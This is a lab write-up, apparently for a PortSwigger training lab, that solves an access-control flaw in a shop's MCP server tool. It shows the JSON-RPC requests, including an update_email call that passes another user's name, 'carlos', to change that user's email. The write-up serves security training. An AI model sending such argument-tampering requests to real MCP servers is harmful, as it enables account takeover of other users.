# Lab 01 — Broken access control in an MCP server tool

> **—** · [Official lab](https://portswigger.net/web-security/mcp/lab-broken-access-control-in-an-mcp-tool)

**Entry point:** `update_email` tool's optional `username` argument · **Auth:** API key as `Bearer` token

## Goal

Change the email address of the user `carlos` through the shop's MCP server at
`/mcp`. Log in with `wiener:peter`.

## Solution

1. Log in to your account and copy the API key shown on the **My account** page.
2. In Burp Repeater, send an `initialize` request to `/mcp` with your API key:

```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer YOUR-API-KEY

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

3. Send a `tools/list` request. Notice that `update_email` accepts an optional
   `username` argument as well as the new email.
4. Call `get_account_details` to confirm that the API key authenticates you as `wiener`.
5. Call `update_email` with `carlos` as the username:

```
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"update_email","arguments":{"email":"attacker@exploit.net","username":"carlos"}}}
```

The server changes the email address of `carlos` instead of your own — lab solved.

## Notes

- Classic IDOR-by-argument: the server derives the target account from what the
  client sends instead of from the authenticated identity.
- Read every tool's **input schema** — arguments a normal client would never
  send are exactly where access control bugs hide.
